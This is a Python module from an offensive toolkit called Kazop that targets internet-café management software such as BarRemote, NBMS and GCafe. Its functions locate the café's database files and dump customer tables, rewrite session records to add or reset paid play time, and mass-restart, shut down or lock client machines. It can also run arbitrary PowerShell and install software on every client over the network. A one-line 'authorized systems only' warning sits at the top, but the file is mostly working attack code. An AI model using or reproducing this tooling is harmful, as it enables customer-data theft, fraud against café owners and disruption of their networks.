"""
Kazop - Module 10: Café Management Exploitation
Can thiệp phần mềm quản lý phòng NET: BarRemote, NBMS, GCafe.
Quản lý thời gian chơi, khách hàng, cộng trừ giờ, dump database.

⚠ CHỈ sử dụng trên hệ thống BẠN ĐƯỢC PHÉP kiểm tra!
"""
import os
import re
import time
import struct
import socket
import sqlite3
import json
from datetime import datetime, timedelta
from core.banner import status, header, subheader, confirm, _c
from core.config import config
from core.utils import timestamp, run_ps, run_cmd, save_report, check_port, grab_banner


# ═══════════════════════════════════════════════════════════
# F49 — CAFÉ SOFTWARE DISCOVERY
# ═══════════════════════════════════════════════════════════
def f49_cafe_discovery(scanner):
    """Discover café management software: BarRemote, NBMS, GCafe, etc."""
    header("F49 — Café Management Software Discovery")

    from colorama import Fore, Style

    target = config.get("target", "")
    findings = []

    # ── Local discovery ──
    subheader("Local Software Detection")

    cafe_software = {
        "BarRemote (Mai Hoàng)": {
            "paths": [
                r"B:\NBMSClient",
                r"C:\Program Files (x86)\BarRemote",
                r"C:\Program Files\BarRemote",
                r"B:\Bclient\NBMSClient",
            ],
            "ports": [4899, 16800, 16900],
            "db_files": ["*.mdb", "*.accdb", "*.db", "*.sqlite"],
            "config": ["config.ini", "setting.ini", "BarRemote.ini"],
        },
        "NBMS (Mai Hoàng)": {
            "paths": [
                r"B:\NBMS",
                r"C:\NBMS",
                r"C:\Program Files\NBMS",
            ],
            "ports": [4899, 16900],
            "db_files": ["NBMS.mdb", "*.accdb", "data.db"],
            "config": ["NBMS.ini", "config.ini"],
        },
        "GCafe": {
            "paths": [
                r"C:\Program Files (x86)\GCafe",
                r"C:\GCafe",
                r"D:\GCafe",
            ],
            "ports": [9800, 9801],
            "db_files": ["gcafe.db", "*.sqlite", "data.mdb"],
            "config": ["gcafe.ini", "config.ini"],
        },
        "CSM (Cyber Station Manager)": {
            "paths": [
                r"C:\Program Files (x86)\CSM",
                r"C:\CSM",
            ],
            "ports": [5050, 5051],
            "db_files": ["csm.db", "*.mdb"],
            "config": ["csm.ini", "config.ini"],
        },
        "ThinManager": {
            "paths": [
                r"C:\Program Files\ThinManager",
            ],
            "ports": [2031],
            "db_files": ["*.db"],
            "config": ["*.ini"],
        },
        "CCBoot": {
            "paths": [
                r"C:\CCBoot",
                r"D:\CCBoot",
            ],
            "ports": [9980, 9981, 66, 67, 69],
            "db_files": ["*.db", "*.ini"],
            "config": ["ccboot.ini", "setting.ini"],
        },
        "FNetClient / UltraVNC": {
            "paths": [
                r"C:\Program Files (x86)\FNetClient",
                r"C:\Program Files\UltraVNC",
            ],
            "ports": [5800, 5900, 16800, 16900],
            "db_files": [],
            "config": ["UltraVNC.ini", "FNetClient.ini"],
        },
    }

    for name, info in cafe_software.items():
        found_path = None
        for path in info["paths"]:
            if os.path.isdir(path):
                found_path = path
                break

        if found_path:
            status(f"{name}: {found_path}", "ok")
            findings.append({
                "name": name,
                "path": found_path,
                "db_files": [],
                "configs": [],
            })

            # Find database files
            for pattern in info.get("db_files", []):
                for root, dirs, files in os.walk(found_path):
                    for f in files:
                        if _match_glob(f, pattern):
                            full = os.path.join(root, f)
                            findings[-1]["db_files"].append(full)
                            status(f"  DB: {full}", "critical")

            # Find config files
            for pattern in info.get("config", []):
                for root, dirs, files in os.walk(found_path):
                    for f in files:
                        if _match_glob(f, pattern):
                            full = os.path.join(root, f)
                            findings[-1]["configs"].append(full)
                            status(f"  Config: {full}", "info")

    # ── Remote port check ──
    if target:
        subheader(f"Remote Service Detection ({target})")

        all_ports = set()
        for info in cafe_software.values():
            all_ports.update(info["ports"])

        for port in sorted(all_ports):
            if check_port(target, port, timeout=3):
                # Match to software
                for name, info in cafe_software.items():
                    if port in info["ports"]:
                        status(f"{target}:{port} — {name}", "ok")
                        break

    config["_cafe_findings"] = findings

    return findings


# ═══════════════════════════════════════════════════════════
# F50 — DUMP CUSTOMER DATABASE
# ═══════════════════════════════════════════════════════════
def f50_dump_customer_db(scanner):
    """Dump customer/player database from café management software."""
    header("F50 — Customer Database Dump")

    from colorama import Fore, Style

    findings = config.get("_cafe_findings", [])

    if not findings:
        status("Run F49 first to discover café software!", "warn")
        # Try common paths anyway
        findings = _quick_db_scan()

    all_dbs = []
    for f in findings:
        all_dbs.extend(f.get("db_files", []))

    # Also scan common locations
    extra_paths = [
        r"B:\NBMS\data",
        r"B:\Bclient\NBMSClient\data",
        r"C:\NBMS\data",
        r"C:\GCafe\data",
        r"C:\BarRemote\data",
    ]

    for path in extra_paths:
        if os.path.isdir(path):
            for f in os.listdir(path):
                full = os.path.join(path, f)
                if f.lower().endswith((".mdb", ".accdb", ".db", ".sqlite", ".sqlite3")):
                    if full not in all_dbs:
                        all_dbs.append(full)

    if not all_dbs:
        status("No database files found.", "info")
        # Manual input
        db_path = input("  Enter database path manually: ").strip()
        if db_path and os.path.isfile(db_path):
            all_dbs.append(db_path)
        else:
            return

    print(f"\n  {Fore.YELLOW}═══ DATABASE FILES FOUND ═══{Style.RESET_ALL}")
    for i, db in enumerate(all_dbs, 1):
        size = os.path.getsize(db) / 1024
        print(f"  [{i}] {db} ({size:.1f} KB)")

    choice = input(f"\n  Dump which? (1-{len(all_dbs)}, or 'all'): ").strip()

    if choice.lower() == "all":
        targets = all_dbs
    elif choice.isdigit() and 1 <= int(choice) <= len(all_dbs):
        targets = [all_dbs[int(choice) - 1]]
    else:
        return

    for db_path in targets:
        _dump_db_file(db_path)


def _dump_db_file(db_path):
    """Dump a database file (SQLite, Access, etc.)."""
    from colorama import Fore, Style

    ext = os.path.splitext(db_path)[1].lower()

    subheader(f"Dumping: {os.path.basename(db_path)}")

    if ext in (".db", ".sqlite", ".sqlite3"):
        _dump_sqlite(db_path)
    elif ext in (".mdb", ".accdb"):
        _dump_access(db_path)
    else:
        # Try as SQLite first
        try:
            _dump_sqlite(db_path)
        except Exception:
            status(f"Unknown format: {ext}", "warn")


def _dump_sqlite(db_path):
    """Dump SQLite database."""
    from colorama import Fore, Style

    try:
        conn = sqlite3.connect(f"file:{db_path}?mode=ro", uri=True)
        cursor = conn.cursor()

        # List tables
        cursor.execute("SELECT name FROM sqlite_master WHERE type='table'")
        tables = [row[0] for row in cursor.fetchall()]

        status(f"Tables: {', '.join(tables)}", "info")

        all_data = {}

        for table in tables:
            try:
                cursor.execute(f"SELECT * FROM [{table}] LIMIT 500")
                columns = [desc[0] for desc in cursor.description]
                rows = cursor.fetchall()

                all_data[table] = {"columns": columns, "rows": rows}

                status(f"  {table}: {len(rows)} rows, {len(columns)} columns", "ok")

                # Print first few rows
                if rows:
                    print(f"  Columns: {', '.join(columns[:10])}")
                    for row in rows[:3]:
                        print(f"  → {row[:8]}")
            except Exception as e:
                status(f"  {table}: error — {e}", "error")

        conn.close()

        # Save as CSV
        for table, data in all_data.items():
            if data["rows"]:
                csv_lines = [",".join(str(c) for c in data["columns"])]
                for row in data["rows"]:
                    csv_lines.append(",".join(
                        f'"{str(v).replace(chr(34), chr(34)+chr(34))}"' for v in row
                    ))

                rpath = save_report(
                    f"db_{os.path.basename(db_path)}_{table}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.csv",
                    "\n".join(csv_lines)
                )
                status(f"  Saved: {rpath}", "ok")

    except Exception as e:
        status(f"SQLite error: {e}", "error")


def _dump_access(db_path):
    """Dump Microsoft Access database via PowerShell/ODBC."""
    from colorama import Fore, Style

    # Try via PowerShell + OleDb
    cmd = f"""
try {{
    $connStr = "Provider=Microsoft.ACE.OLEDB.12.0;Data Source='{db_path}'"
    $conn = New-Object System.Data.OleDb.OleDbConnection($connStr)
    $conn.Open()
    $schema = $conn.GetOleDbSchemaTable([System.Data.OleDb.OleDbSchemaGuid]::Tables, $null)
    $tables = $schema | Where-Object {{ $_.TABLE_TYPE -eq 'TABLE' }} | Select-Object -ExpandProperty TABLE_NAME
    foreach ($t in $tables) {{
        "TABLE: $t"
        $cmd = $conn.CreateCommand()
        $cmd.CommandText = "SELECT TOP 100 * FROM [$t]"
        $adapter = New-Object System.Data.OleDb.OleDbDataAdapter($cmd)
        $dt = New-Object System.Data.DataTable
        $adapter.Fill($dt) | Out-Null
        $dt | ConvertTo-Csv -NoTypeInformation | Out-String
        "---END_TABLE---"
    }}
    $conn.Close()
}} catch {{
    "FAIL: $_"
}}
"""
    stdout, _, rc = run_ps(cmd)

    if stdout and "FAIL" not in stdout:
        # Parse output
        current_table = None
        current_csv = []

        for line in stdout.split("\n"):
            if line.startswith("TABLE: "):
                if current_table and current_csv:
                    rpath = save_report(
                        f"access_{current_table}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.csv",
                        "\n".join(current_csv)
                    )
                    status(f"  {current_table}: saved {rpath}", "ok")

                current_table = line[7:].strip()
                current_csv = []
                status(f"  Table: {current_table}", "info")
            elif line.strip() == "---END_TABLE---":
                if current_table and current_csv:
                    rpath = save_report(
                        f"access_{current_table}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.csv",
                        "\n".join(current_csv)
                    )
                    status(f"  {current_table}: saved {rpath}", "ok")
                current_table = None
                current_csv = []
            elif current_table:
                current_csv.append(line)

        # Last table
        if current_table and current_csv:
            rpath = save_report(
                f"access_{current_table}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.csv",
                "\n".join(current_csv)
            )
    else:
        status("Access OLEDB driver not installed or access denied.", "warn")
        status("Install: Microsoft Access Database Engine (32/64-bit)", "info")


# ═══════════════════════════════════════════════════════════
# F51 — PLAYER TIME MANAGEMENT
# ═══════════════════════════════════════════════════════════
def f51_player_time_mgmt(scanner):
    """Quản lý thời gian chơi: xem, cộng, trừ giờ cho khách."""
    header("F51 — Player Time Management")

    from colorama import Fore, Style

    target = config.get("target", "")

    print(f"""
  {Fore.YELLOW}═══ QUẢN LÝ THỜI GIAN CHƠI ═══{Style.RESET_ALL}

  {Fore.CYAN}[1]{Style.RESET_ALL} Xem danh sách máy đang chơi (active sessions)
  {Fore.CYAN}[2]{Style.RESET_ALL} Xem thời gian còn lại từng máy
  {Fore.CYAN}[3]{Style.RESET_ALL} Cộng thời gian cho máy
  {Fore.CYAN}[4]{Style.RESET_ALL} Trừ thời gian cho máy
  {Fore.CYAN}[5]{Style.RESET_ALL} Reset thời gian (đặt lại)
  {Fore.CYAN}[6]{Style.RESET_ALL} Lock/Unlock máy
  {Fore.CYAN}[7]{Style.RESET_ALL} Restart máy từ xa
  {Fore.CYAN}[8]{Style.RESET_ALL} Shutdown máy từ xa
  {Fore.CYAN}[9]{Style.RESET_ALL} Send message đến máy
  {Fore.CYAN}[0]{Style.RESET_ALL} Thao tác hàng loạt (tất cả máy)
""")

    choice = input(f"  {Fore.GREEN}kazop{Style.RESET_ALL}:{Fore.CYAN}time{Style.RESET_ALL}> ").strip()

    if choice == "1":
        _list_active_sessions()
    elif choice == "2":
        _show_remaining_time()
    elif choice == "3":
        _modify_time("add")
    elif choice == "4":
        _modify_time("subtract")
    elif choice == "5":
        _modify_time("reset")
    elif choice == "6":
        _lock_unlock_machine()
    elif choice == "7":
        _remote_restart()
    elif choice == "8":
        _remote_shutdown()
    elif choice == "9":
        _send_message()
    elif choice == "0":
        _bulk_operations()


def _list_active_sessions():
    """List active gaming sessions on all client machines."""
    from colorama import Fore, Style

    machines = config.get("_mass_machines", [])

    if not machines:
        # Discover from network
        status("Scanning for active clients...", "run")
        target = config.get("target", "")
        if target:
            prefix = target.rsplit(".", 1)[0]
            # Quick ping sweep
            stdout, _, _ = run_ps(
                f'1..254 | ForEach-Object {{ '
                f'$ip = "{prefix}.$_"; '
                f'if (Test-Connection -ComputerName $ip -Count 1 -Quiet -TimeoutSeconds 1) '
                f'{{ $ip }} }}'
            )
            if stdout:
                ips = [ip.strip() for ip in stdout.split("\n") if ip.strip()]
                from modules.mass import MachineResult
                machines = [MachineResult(ip) for ip in ips]
                for m in machines:
                    m.status = "online"
                    m.role = "client"

    if not machines:
        status("No clients found.", "info")
        return

    print(f"\n  {Fore.YELLOW}═══ ACTIVE MACHINES ═══{Style.RESET_ALL}")
    print(f"  {'#':<4} {'IP':<16} {'Hostname':<15} {'Status':<10} {'User':<15} {'Uptime'}")
    print(f"  {'─'*4} {'─'*16} {'─'*15} {'─'*10} {'─'*15} {'─'*10}")

    active = 0
    for i, m in enumerate(machines, 1):
        if m.role not in ("client", "unknown"):
            continue

        # Get logged-in user
        stdout, _, rc = run_ps(
            f'try {{ (Get-WmiObject Win32_ComputerSystem -ComputerName {m.ip} '
            f'-ErrorAction Stop).UserName }} catch {{ "N/A" }}'
        )
        user = stdout.strip() if stdout and rc == 0 else "N/A"

        # Get uptime
        stdout2, _, _ = run_ps(
            f'try {{ $os = Get-WmiObject Win32_OperatingSystem -ComputerName {m.ip} -ErrorAction Stop; '
            f'$boot = $os.ConvertToDateTime($os.LastBootUpTime); '
            f'$up = (Get-Date) - $boot; '
            f'"{0}h {1}m" -f [int]$up.TotalHours, $up.Minutes }} catch {{ "N/A" }}'
        )
        uptime = stdout2.strip() if stdout2 else "N/A"

        stat = f"{Fore.GREEN}Online{Style.RESET_ALL}"
        if user and user != "N/A":
            active += 1

        print(f"  {i:<4} {m.ip:<16} {str(m.hostname or '?')[:14]:<15} "
              f"{stat:<19} {user[:14]:<15} {uptime}")

    status(f"Active sessions: {active}/{len(machines)}", "info")


def _show_remaining_time():
    """Show remaining time for clients (from café software DB or process)."""
    from colorama import Fore, Style

    # Try to find NBMS/BarRemote database
    db_paths = [
        r"B:\NBMS\data\NBMS.mdb",
        r"B:\Bclient\NBMSClient\data\data.db",
        r"C:\NBMS\data.db",
        r"C:\BarRemote\data.mdb",
    ]

    for db in db_paths:
        if os.path.isfile(db):
            status(f"Found database: {db}", "ok")
            if db.endswith((".db", ".sqlite", ".sqlite3")):
                try:
                    conn = sqlite3.connect(f"file:{db}?mode=ro", uri=True)
                    cursor = conn.cursor()
                    cursor.execute("SELECT name FROM sqlite_master WHERE type='table'")
                    tables = [r[0] for r in cursor.fetchall()]

                    # Look for session/time tables
                    time_tables = [t for t in tables if any(
                        kw in t.lower() for kw in
                        ["session", "time", "play", "user", "client", "machine", "computer"]
                    )]

                    for table in time_tables:
                        cursor.execute(f"SELECT * FROM [{table}] LIMIT 20")
                        cols = [d[0] for d in cursor.description]
                        rows = cursor.fetchall()

                        print(f"\n  {Fore.YELLOW}Table: {table}{Style.RESET_ALL}")
                        print(f"  Columns: {', '.join(cols)}")
                        for row in rows:
                            print(f"  {row}")

                    conn.close()
                except Exception as e:
                    status(f"DB error: {e}", "error")
            break
    else:
        status("No café database found — using process monitoring.", "info")

        # Fallback: check running timers
        machines = config.get("_mass_machines", [])
        if machines:
            for m in machines:
                if m.role != "client":
                    continue
                stdout, _, _ = run_ps(
                    f'try {{ Get-WmiObject Win32_ComputerSystem -ComputerName {m.ip} '
                    f'-ErrorAction Stop | Select-Object Name, UserName | Format-List }} '
                    f'catch {{ }}'
                )
                if stdout:
                    print(f"  {m.ip}: {stdout.strip()}")


def _modify_time(action):
    """Add/subtract/reset time for a client machine."""
    from colorama import Fore, Style

    machine_ip = input("  Machine IP: ").strip()
    if not machine_ip:
        return

    if action == "reset":
        minutes = int(input("  Set time to (minutes): ").strip() or "60")
    elif action == "add":
        minutes = int(input("  Minutes to add: ").strip() or "30")
    elif action == "subtract":
        minutes = int(input("  Minutes to subtract: ").strip() or "30")
    else:
        return

    # Try to find the café software's time management method

    # Method 1: Direct database modification
    db_paths = [
        r"B:\NBMS\data\NBMS.mdb",
        r"B:\Bclient\NBMSClient\data\data.db",
    ]

    for db in db_paths:
        if os.path.isfile(db) and db.endswith((".db", ".sqlite")):
            try:
                conn = sqlite3.connect(db)
                cursor = conn.cursor()

                # Look for session tables and modify
                cursor.execute("SELECT name FROM sqlite_master WHERE type='table'")
                tables = [r[0] for r in cursor.fetchall()]

                for table in tables:
                    if any(kw in table.lower() for kw in ["session", "time", "play"]):
                        cursor.execute(f"PRAGMA table_info([{table}])")
                        cols = [r[1] for r in cursor.fetchall()]

                        # Find time/duration column
                        time_col = None
                        ip_col = None
                        for col in cols:
                            if any(kw in col.lower() for kw in ["time", "duration", "minute", "remain"]):
                                time_col = col
                            if any(kw in col.lower() for kw in ["ip", "machine", "computer", "addr"]):
                                ip_col = col

                        if time_col and ip_col:
                            if action == "add":
                                sql = f"UPDATE [{table}] SET [{time_col}] = [{time_col}] + {minutes} WHERE [{ip_col}] LIKE '%{machine_ip}%'"
                            elif action == "subtract":
                                sql = f"UPDATE [{table}] SET [{time_col}] = [{time_col}] - {minutes} WHERE [{ip_col}] LIKE '%{machine_ip}%'"
                            elif action == "reset":
                                sql = f"UPDATE [{table}] SET [{time_col}] = {minutes} WHERE [{ip_col}] LIKE '%{machine_ip}%'"

                            if confirm(f"Execute: {sql}?"):
                                cursor.execute(sql)
                                conn.commit()
                                status(f"Time modified for {machine_ip}!", "ok")

                conn.close()
                return
            except Exception as e:
                status(f"DB error: {e}", "error")

    # Method 2: Remote command execution approach
    status("No direct DB access. Using remote command approach...", "info")

    if action == "reset":
        status(f"Setting time for {machine_ip} to {minutes} minutes", "run")
    elif action == "add":
        status(f"Adding {minutes} minutes to {machine_ip}", "run")
    elif action == "subtract":
        status(f"Subtracting {minutes} minutes from {machine_ip}", "run")

    # Try sending command to café management port
    for port in [4899, 9800, 16900]:
        if check_port(machine_ip, port, timeout=3):
            status(f"Café management port {port} open — sending command", "info")
            # Protocol-specific commands would go here
            break

    status("Manual time adjustment required via café software UI.", "info")
    print(f"""
  {Fore.YELLOW}Manual methods:{Style.RESET_ALL}
  1. BarRemote: Mở BarMonitor → chọn máy → Cộng/Trừ giờ
  2. GCafe:     Mở GCafe Server → Sessions → Edit time
  3. NBMS:      Mở NBMS → Client list → Modify session
""")


def _lock_unlock_machine():
    """Lock or unlock a client machine."""
    from colorama import Fore, Style

    machine_ip = input("  Machine IP: ").strip()
    if not machine_ip:
        return

    action = input("  [L]ock or [U]nlock: ").strip().upper()

    if action == "L":
        # Lock screen via remote command
        cmd = f'Invoke-Command -ComputerName {machine_ip} -ScriptBlock {{ rundll32.exe user32.dll,LockWorkStation }}'
        if confirm(f"Lock {machine_ip}?"):
            stdout, _, rc = run_ps(cmd)
            status("Machine locked!" if rc == 0 else "Lock failed!", "ok" if rc == 0 else "error")

    elif action == "U":
        status("Unlock requires user credentials — cannot unlock remotely.", "info")
        status("Use VNC to visually unlock, or restart the machine.", "info")


def _remote_restart():
    """Restart a client machine remotely."""
    from colorama import Fore, Style

    machine_ip = input("  Machine IP (or 'all' for all clients): ").strip()

    if machine_ip.lower() == "all":
        machines = config.get("_mass_machines", [])
        clients = [m for m in machines if m.role == "client"]

        if not clients:
            status("No clients discovered. Run F31 first.", "warn")
            return

        if not confirm(f"Restart ALL {len(clients)} client machines?"):
            return

        for m in clients:
            stdout, _, rc = run_cmd(
                f'shutdown /r /t 5 /f /m \\\\{m.ip} /c "Kazop: System restart"',
                timeout=10, shell=True
            )
            stat = "ok" if rc == 0 else "error"
            status(f"  {m.ip}: {'restarting' if rc == 0 else 'failed'}", stat)

    elif machine_ip:
        delay = input("  Delay (seconds, default 5): ").strip() or "5"
        reason = input("  Reason (optional): ").strip() or "System maintenance"

        if confirm(f"Restart {machine_ip} in {delay}s?"):
            cmd = f'shutdown /r /t {delay} /f /m \\\\{machine_ip} /c "{reason}"'
            stdout, _, rc = run_cmd(cmd, timeout=10, shell=True)
            status("Restart command sent!" if rc == 0 else "Failed!", "ok" if rc == 0 else "error")


def _remote_shutdown():
    """Shutdown a client machine remotely."""
    from colorama import Fore, Style

    machine_ip = input("  Machine IP (or 'all'): ").strip()

    if machine_ip.lower() == "all":
        machines = config.get("_mass_machines", [])
        clients = [m for m in machines if m.role == "client"]

        if confirm(f"Shutdown ALL {len(clients)} client machines?"):
            for m in clients:
                run_cmd(
                    f'shutdown /s /t 5 /f /m \\\\{m.ip} /c "Kazop: System shutdown"',
                    timeout=10, shell=True
                )
                status(f"  {m.ip}: shutting down", "run")
    elif machine_ip:
        if confirm(f"Shutdown {machine_ip}?"):
            run_cmd(
                f'shutdown /s /t 5 /f /m \\\\{machine_ip} /c "System shutdown"',
                timeout=10, shell=True
            )
            status("Shutdown command sent!", "ok")


def _send_message():
    """Send a message to a client machine."""
    from colorama import Fore, Style

    machine_ip = input("  Machine IP (or 'all'): ").strip()
    message = input("  Message: ").strip()

    if not message:
        return

    if machine_ip.lower() == "all":
        machines = config.get("_mass_machines", [])
        for m in machines:
            if m.role == "client":
                run_cmd(f'msg * /server:{m.ip} "{message}"', timeout=5, shell=True)
    elif machine_ip:
        cmd = f'msg * /server:{machine_ip} "{message}"'
        stdout, _, rc = run_cmd(cmd, timeout=10, shell=True)
        if rc != 0:
            # Fallback: PowerShell popup
            ps = (
                f'Invoke-Command -ComputerName {machine_ip} -ScriptBlock {{ '
                f'Add-Type -AssemblyName PresentationFramework; '
                f'[System.Windows.MessageBox]::Show("{message}", "Thông báo từ quản lý") }}'
            )
            run_ps(ps)
        status("Message sent!", "ok")


def _bulk_operations():
    """Bulk operations on all client machines."""
    from colorama import Fore, Style

    machines = config.get("_mass_machines", [])
    clients = [m for m in machines if m.role == "client"]

    if not clients:
        status("No clients found. Run F31 first.", "warn")
        return

    print(f"""
  {Fore.YELLOW}═══ BULK OPERATIONS ({len(clients)} clients) ═══{Style.RESET_ALL}

  {Fore.CYAN}[1]{Style.RESET_ALL} Restart tất cả máy
  {Fore.CYAN}[2]{Style.RESET_ALL} Shutdown tất cả máy
  {Fore.CYAN}[3]{Style.RESET_ALL} Lock tất cả máy
  {Fore.CYAN}[4]{Style.RESET_ALL} Send message tất cả máy
  {Fore.CYAN}[5]{Style.RESET_ALL} Run script trên tất cả máy
  {Fore.CYAN}[6]{Style.RESET_ALL} Cài phần mềm trên tất cả máy
  {Fore.CYAN}[7]{Style.RESET_ALL} Kill process trên tất cả máy
""")

    choice = input("  > ").strip()

    if choice == "1":
        if confirm(f"Restart ALL {len(clients)} machines?"):
            for m in clients:
                run_cmd(f'shutdown /r /t 10 /f /m \\\\{m.ip}', timeout=5, shell=True)
                status(f"  {m.ip}: restart sent", "run")

    elif choice == "2":
        if confirm(f"Shutdown ALL {len(clients)} machines?"):
            for m in clients:
                run_cmd(f'shutdown /s /t 10 /f /m \\\\{m.ip}', timeout=5, shell=True)

    elif choice == "3":
        for m in clients:
            run_ps(f'Invoke-Command -ComputerName {m.ip} -ScriptBlock {{ rundll32.exe user32.dll,LockWorkStation }} -ErrorAction SilentlyContinue')

    elif choice == "4":
        msg = input("  Message: ").strip()
        if msg:
            for m in clients:
                run_cmd(f'msg * /server:{m.ip} "{msg}"', timeout=5, shell=True)

    elif choice == "5":
        script = input("  PowerShell script/command: ").strip()
        if script and confirm(f"Run on {len(clients)} machines?"):
            for m in clients:
                stdout, _, rc = run_ps(
                    f'Invoke-Command -ComputerName {m.ip} -ScriptBlock {{ {script} }} -ErrorAction SilentlyContinue'
                )
                res = stdout.strip()[:60] if stdout else "no output"
                status(f"  {m.ip}: {res}", "ok" if rc == 0 else "error")

    elif choice == "6":
        installer_path = input("  Installer path (UNC or local): ").strip()
        args = input("  Silent install args (e.g. /S /silent): ").strip() or "/S"
        if installer_path and confirm(f"Install on {len(clients)} machines?"):
            for m in clients:
                run_ps(
                    f'Invoke-Command -ComputerName {m.ip} -ScriptBlock {{ '
                    f'Start-Process "{installer_path}" -ArgumentList "{args}" -Wait '
                    f'}} -ErrorAction SilentlyContinue'
                )
                status(f"  {m.ip}: installing", "run")

    elif choice == "7":
        proc_name = input("  Process name (e.g. chrome): ").strip()
        if proc_name and confirm(f"Kill {proc_name} on {len(clients)} machines?"):
            for m in clients:
                run_ps(
                    f'Invoke-Command -ComputerName {m.ip} -ScriptBlock {{ '
                    f'Stop-Process -Name "{proc_name}" -Force -ErrorAction SilentlyContinue '
                    f'}} -ErrorAction SilentlyContinue'
                )
                status(f"  {m.ip}: killed {proc_name}", "ok")


# ═══════════════════════════════════════════════════════════
# UTILITY
# ═══════════════════════════════════════════════════════════
def _match_glob(filename, pattern):
    """Simple glob matching."""
    if pattern.startswith("*"):
        return filename.lower().endswith(pattern[1:].lower())
    return filename.lower() == pattern.lower()


def _quick_db_scan():
    """Quick scan for café databases."""
    findings = []
    scan_dirs = [
        "B:\\", "C:\\", "D:\\", "G:\\",
    ]

    for base in scan_dirs:
        if not os.path.isdir(base):
            continue
        try:
            for item in os.listdir(base):
                full = os.path.join(base, item)
                if os.path.isdir(full) and any(
                    kw in item.lower() for kw in
                    ["nbms", "bar", "gcafe", "cafe", "net", "csm", "ccboot"]
                ):
                    findings.append({
                        "name": item,
                        "path": full,
                        "db_files": [],
                        "configs": [],
                    })
                    # Scan for DB files
                    for root, dirs, files in os.walk(full):
                        for f in files:
                            if f.lower().endswith((".mdb", ".accdb", ".db", ".sqlite")):
                                findings[-1]["db_files"].append(os.path.join(root, f))
        except PermissionError:
            pass

    return findings


def run_all(scanner):
    """Run café management discovery flows."""
    f49_cafe_discovery(scanner)
    f50_dump_customer_db(scanner)
